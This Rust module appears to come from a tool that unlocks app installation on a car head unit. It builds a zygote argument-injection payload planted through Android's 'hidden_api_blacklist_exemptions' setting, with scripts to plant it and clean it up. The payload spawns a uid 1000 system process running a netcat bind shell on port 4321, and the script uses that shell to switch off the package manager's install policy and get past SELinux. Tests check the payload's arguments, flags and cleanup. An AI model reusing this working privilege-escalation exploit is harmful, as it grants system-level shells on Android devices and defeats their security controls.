//! Preparing the firmware's installer: the payload string, the two scripts
//! that plant and remove it, and the two settings that say whether it worked.
//!
//! These are the two operations the **Prepare for installation** card names:
//!
//! - **Android settings** — `hidden_api_blacklist_exemptions`, the setting the
//!   firmware itself carries. The system server hands its value to zygote, and
//!   zygote reads the argument list that follows it. Planting a payload there
//!   raises a separate process as uid 1000 (`u:r:system_app:s0`) listening on
//!   a local port: a shell that may write system properties. Nothing about the
//!   payload replaces the application that triggered it, and nothing it runs
//!   outlives the head unit's next start.
//! - **Install policy** — `sys.config.app_install_disabled`, the property the
//!   package manager reads at its own startup. While it reads `true` the
//!   firmware checks both the ADB whitelist and the allowed installer, and
//!   answers `not support adb install <package>`; setting it to `false`
//!   switches both checks off. The property belongs to the system context, so
//!   an ordinary ADB shell (uid 2000, `u:r:shell:s0`) is refused by SELinux —
//!   which is the whole reason the setting above is planted first.
//!
//! The two run as **one confirmed procedure**, in this order: plant the
//! setting, write the property through the raised shell, then clean the
//! setting up again. The cleanup is a separate call on purpose, so that a
//! cancellation between the two still leaves the head unit clean, and so the
//! operator sees which of the two operations finished.
//!
//! What this module fixes, from the recipe that proved itself on the car:
//!
//! - `--runtime-flags=2049`, the value the firmware's own tool uses. The
//!   larger flags used earlier in development desynchronised AMS from zygote
//!   and left the screen black after a restart.
//! - No `exec` of the triggered application. The payload only listens; the
//!   application zygote was asked for is started by itself.
//! - The cleanup is checked: the setting must read `null` afterwards, and is
//!   deleted a second time if it does not. A payload left armed in the setting
//!   is what zygote replays at every start, which is how a head unit once came
//!   up with a black screen and no ADB.
//!
//! The property is *not* restarted here. `ctl.restart zygote` applies it, and
//! also drops USB back to Host, so the operator decides when that happens.

/// What a preparation ended as.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Unlock {
    /// The property already read `false`: nothing was planted and nothing
    /// changed on the head unit.
    Ready,
    /// The property was set to `false` through the raised shell, and the
    /// setting was read back as `null`.
    Unlocked,
    /// The property did not change. The text is what the head unit said, which
    /// is the whole point: a preparation that failed has to name itself.
    Blocked {
        /// Whether the policy read `false` afterwards. A pass that switched it
        /// and then left the payload armed failed one operation, not both.
        policy: bool,
        /// Whether the payload was still armed in the setting afterwards, which
        /// is the state zygote would replay at the next start.
        armed: bool,
        /// What the head unit printed that explains the refusal.
        reason: String,
    },
}

impl std::fmt::Display for Unlock {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Ready => formatter.write_str("the installer checks were already off"),
            Self::Unlocked => formatter.write_str("the installer checks are off"),
            Self::Blocked { reason, armed, .. } => {
                write!(formatter, "the installer checks are still on: {reason}")?;
                if *armed {
                    formatter.write_str(", and the payload is still armed")?;
                }
                Ok(())
            }
        }
    }
}

/// The setting whose value zygote turns into an argument list — the card's
/// **Android settings** operation.
pub const SETTING: &str = "hidden_api_blacklist_exemptions";

/// The property the package manager reads at its own startup — the card's
/// **Install policy** operation.
pub const PROPERTY: &str = "sys.config.app_install_disabled";

/// The value of that property which switches the installer checks off.
pub const PROPERTY_OFF: &str = "false";

/// Where the raised system shell listens.
pub const PORT: &str = "4321";

/// The script uploaded for one preparation. It is a delivery vehicle: every
/// run pushes it again and removes it once the verdict is in.
pub const SCRIPT: &str = "/data/local/tmp/ez6-prepare.sh";

/// The payload: a listener as uid 1000, and nothing else.
///
/// The second line is the argument count the zygote reads next, and it counts
/// the options below it: `--runtime-args` through the `--invoke-with` command.
pub fn payload() -> String {
    [
        "LClass1;->method1(",
        "10",
        "--runtime-args",
        "--setuid=1000",
        "--setgid=1000",
        "--runtime-flags=2049",
        "--mount-external-full",
        "--setgroups=3003",
        "--nice-name=runnetcat",
        "--seinfo=platform:targetSdkVersion=30:complete",
        "--invoke-with",
        &format!("toybox nc -s 127.0.0.1 -p {PORT} -L /system/bin/sh -l;"),
    ]
    .join("\n")
}

/// The call that arms the setting and writes the policy.
pub const PLANT: &str = "plant";

/// The call that removes the setting again and proves it is gone.
pub const CLEAN: &str = "clean";

/// The script the head unit runs, shipped as a file and pushed per pass.
const TEMPLATE: &str = include_str!("../Assets/ez6-prepare.sh");

/// The script for this head unit: the shipped file with the constants of this
/// module substituted into it.
///
/// One file and two calls, because the two calls are two different moments of
/// one operation. The cleanup has to be a call of its own so that the program
/// can run it whatever happened to the plant — a killed plant, a failed shell,
/// a worker that stopped early — and an armed payload is the one thing the
/// head unit cannot be left with: zygote replays it at every start.
///
/// The file is a delivery vehicle: every pass pushes it again, and the verdict
/// comes from the program's own read-back commands, never from this script.
/// Line endings are `\n`: the head unit's `sh` does not excuse `\r\n`,
/// the file may be checked out with the platform's own.
pub fn script() -> String {
    TEMPLATE
        .replace("@SETTING@", SETTING)
        .replace("@PROPERTY@", PROPERTY)
        .replace("@OFF@", PROPERTY_OFF)
        .replace("@PORT@", PORT)
        .replace("@PAYLOAD@", &payload())
        .replace("\r\n", "\n")
}

/// One line of a script's answer, as `prop=<value>` or `setting=<value>`.
pub fn reported<'a>(output: &'a str, key: &str) -> Option<&'a str> {
    let prefix = format!("{key}=");

    output.lines().map(str::trim).find_map(|line| {
        line.strip_prefix(&prefix)
            .map(str::trim)
            .filter(|value| !value.is_empty())
    })
}

#[cfg(test)]
mod tests {
    #![expect(
        clippy::expect_used,
        reason = "a test reports a problem by panicking, and expect is the shortest way to say which assertion failed"
    )]
    use super::*;
    use anyhow::Result;

    /// The flags that once left the screen black are the ones this module must
    /// not grow again: they reach zygote with every application start, so a
    /// wrong value is a wrong value on every boot.
    #[test]
    fn the_payload_raises_a_listener_with_the_firmware_flags() {
        let payload = payload();
        assert!(payload.contains("--runtime-flags=2049"), "{payload}");
        assert!(!payload.contains("43267"), "{payload}");
        assert!(
            payload.contains(&format!("toybox nc -s 127.0.0.1 -p {PORT} -L")),
            "{payload}"
        );
        // The listener is a system process, which is the only reason for it.
        assert!(payload.contains("--setuid=1000"), "{payload}");
        assert!(payload.contains("--setgid=1000"), "{payload}");
    }

    /// A payload that runs the triggered application hands zygote a pid the
    /// activity manager never asked for. The listener is the whole job.
    #[test]
    fn the_payload_never_runs_the_application_it_triggered() {
        let payload = payload();
        for forbidden in ["exec", "boot.sh", "app_process", "ActivityThread"] {
            assert!(
                !payload.contains(forbidden),
                "the payload must not run {forbidden}: {payload}"
            );
        }
    }

    /// The argument count on the second line is what zygote reads next, so a
    /// new option in the payload has to be counted.
    #[test]
    fn the_payload_counts_its_own_arguments() -> Result<()> {
        let text = payload();
        let payload: Vec<&str> = text.lines().collect();
        let declared: usize = payload[1]
            .parse()
            .map_err(|error| anyhow::anyhow!("the argument count is not a number: {error}"))?;
        // The count includes the `--invoke-with` command itself.
        let options = payload.len() - 2;
        assert_eq!(
            declared, options,
            "the payload declares {declared} of {options}"
        );
        assert!(
            payload
                .last()
                .is_some_and(|line| line.starts_with("toybox nc")),
            "{text}"
        );
        Ok(())
    }

    /// Both operations are in one script and one payload, and the payload is
    /// planted exactly once: a second plant would arm zygote twice.
    #[test]
    fn the_script_plants_once_and_names_both_operations() {
        let script = script();
        assert_eq!(
            script.matches("settings put global \"$SETTINGS\"").count(),
            1,
            "the payload is planted once: {script}"
        );
        // The property is written through the raised shell, and read back in
        // the same connection, so a refusal is reported rather than guessed.
        assert!(
            script.contains(r#"printf 'id\nsetprop %s %s\ngetprop %s\nexit\n'"#),
            "the policy is written and read back in one connection: {script}"
        );
        assert!(
            script.contains("toybox nc -w 10 127.0.0.1"),
            "the connection that raises the shell carries a timeout: {script}"
        );
    }

    /// A payload left armed is replayed by zygote at every start, which is how
    /// the head unit once came up without a screen. The clean call therefore
    /// deletes the setting, and deletes it again when the read-back disagrees.
    #[test]
    fn the_script_cleans_up_and_proves_the_cleanup() {
        let script = script();
        let deletes = script
            .matches("settings delete global \"$SETTINGS\"")
            .count();
        assert!(
            deletes >= 2,
            "the setting is deleted and rechecked: {deletes}"
        );
        assert!(
            script.contains(r#"if [ "$(settings get global "$SETTINGS")" != "null" ]; then"#),
            "the cleanup is verified against the setting itself"
        );
        // Both answers the caller reads back are printed.
        assert!(
            script.contains(r#"echo "prop=$(getprop $PROPERTY)""#),
            "{script}"
        );
        assert!(script.contains(r#"echo "setting=$(settings get global "$SETTINGS")""#));
    }

    /// One confirmation, one worker and one command: the two operations run
    /// in a single invocation, so a pass cannot be cut short between them and
    /// leave the head unit half prepared.
    /// One file and two calls: the cleanup is a call of its own so that the
    /// pass can run it whatever happened to the plant, and the plant is the
    /// only call that arms anything.
    #[test]
    fn the_cleanup_is_a_call_of_its_own() {
        let script = script();
        assert!(
            script.contains(&format!("{PLANT})")),
            "the plant call is named: {script}"
        );
        assert!(
            script.contains(&format!("{CLEAN})")),
            "the cleanup call is named: {script}"
        );
        let clean = script
            .split(&format!("{CLEAN})"))
            .nth(1)
            .expect("the cleanup call follows");
        assert!(
            !clean.contains("settings put"),
            "the cleanup plants: {clean}"
        );
        assert!(
            !clean.contains("setprop "),
            "the cleanup writes the policy: {clean}"
        );
        // An unknown call says so instead of doing something.
        assert!(
            clean.contains("expected plant or clean"),
            "an unknown call is reported: {clean}"
        );
        // The plant settles the setting it armed inside its own call, so a
        // pass cut short before the cleanup call still leaves nothing behind.
        let plant = script
            .split(&format!("{CLEAN})"))
            .next()
            .expect("the plant call comes first");
        assert!(
            plant.contains("settings delete global"),
            "the plant settles its own setting: {plant}"
        );
        assert!(
            plant.contains("still armed after the plant"),
            "a residue the plant could not clear is named: {plant}"
        );
        // The order inside the plant is the order that matters: arm, write,
        // and clear a residue an earlier pass left behind.
        let arm = script.find("settings put global").expect("the payload");
        let write = script.find("setprop %s %s").expect("the property");
        let clear = script[write..]
            .find("settings delete global")
            .map(|at| write + at)
            .expect("the cleanup follows the write");
        assert!(
            arm < write && write < clear,
            "the order is plant, write, clean: {script}"
        );
    }

    /// The file is shipped and the constants of this module are substituted
    /// into it, so a placeholder left in the rendered script would reach the
    /// head unit as a literal `@PAYLOAD@`.
    #[test]
    fn the_shipped_file_carries_no_placeholder() {
        let script = script();
        assert!(!script.contains('@'), "a placeholder is left: {script}");
        for expected in [SETTING, PROPERTY, PROPERTY_OFF, PORT] {
            assert!(script.contains(expected), "missing {expected}: {script}");
        }
        assert!(script.contains(&payload()), "the payload is substituted");
    }

    /// A blocked preparation names itself: when the property still reads on,
    /// or the payload is still armed, the script says so, and "failed" is the
    /// word the reader of the answer scans for.
    #[test]
    fn a_blocked_preparation_names_what_did_not_go_through() {
        let script = script();
        assert!(
            script.contains("failed to switch $PROPERTY to $OFF"),
            "the refusal is named: {script}"
        );
        assert!(
            script.contains("still armed after the cleanup"),
            "the residue is named: {script}"
        );
        // Both notes precede the verdict lines, so they are part of the answer.
        let note = script.find("note=").expect("a note is present");
        let verdict = script
            .find(r#"echo "prop="#)
            .expect("the verdict is present");
        assert!(note < verdict, "the notes are printed before the verdict");
    }

    /// The property is applied by restarting the framework, which drops USB.
    /// That decision belongs to the operator, so the script does not take it.
    #[test]
    fn the_script_does_not_restart_the_head_unit() {
        let script = script();
        for forbidden in ["ctl.restart", "reboot", "sleep 30"] {
            assert!(
                !script.contains(forbidden),
                "the script must not restart the head unit with {forbidden}: {script}"
            );
        }
    }

    #[test]
    fn the_script_is_written_with_unix_line_endings() {
        assert!(
            !script().contains('\r'),
            "the head unit's sh reads \\r\\n badly"
        );
    }

    #[test]
    fn a_reported_value_is_read_back_from_the_scripts_answer() {
        let output = "uid=1000(system)\nprop=false\nsetting=null\n";
        assert_eq!(reported(output, "prop"), Some("false"));
        assert_eq!(reported(output, "setting"), Some("null"));
        assert_eq!(reported(output, "missing"), None);
        assert_eq!(reported("prop=\n", "prop"), None);
    }

    /// A blocked preparation says so, and says whether the payload was left
    /// behind — the two answers an operator needs after a failure.
    #[test]
    fn a_blocked_result_reports_the_reason_and_the_residue() {
        let blocked = Unlock::Blocked {
            policy: false,
            reason: "the listener never answered".to_owned(),
            armed: true,
        };
        let text = blocked.to_string();
        assert!(text.contains("the listener never answered"), "{text}");
        assert!(text.contains("still armed"), "{text}");
        assert_eq!(
            Unlock::Ready.to_string(),
            "the installer checks were already off"
        );
        assert_eq!(Unlock::Unlocked.to_string(), "the installer checks are off");
    }
}
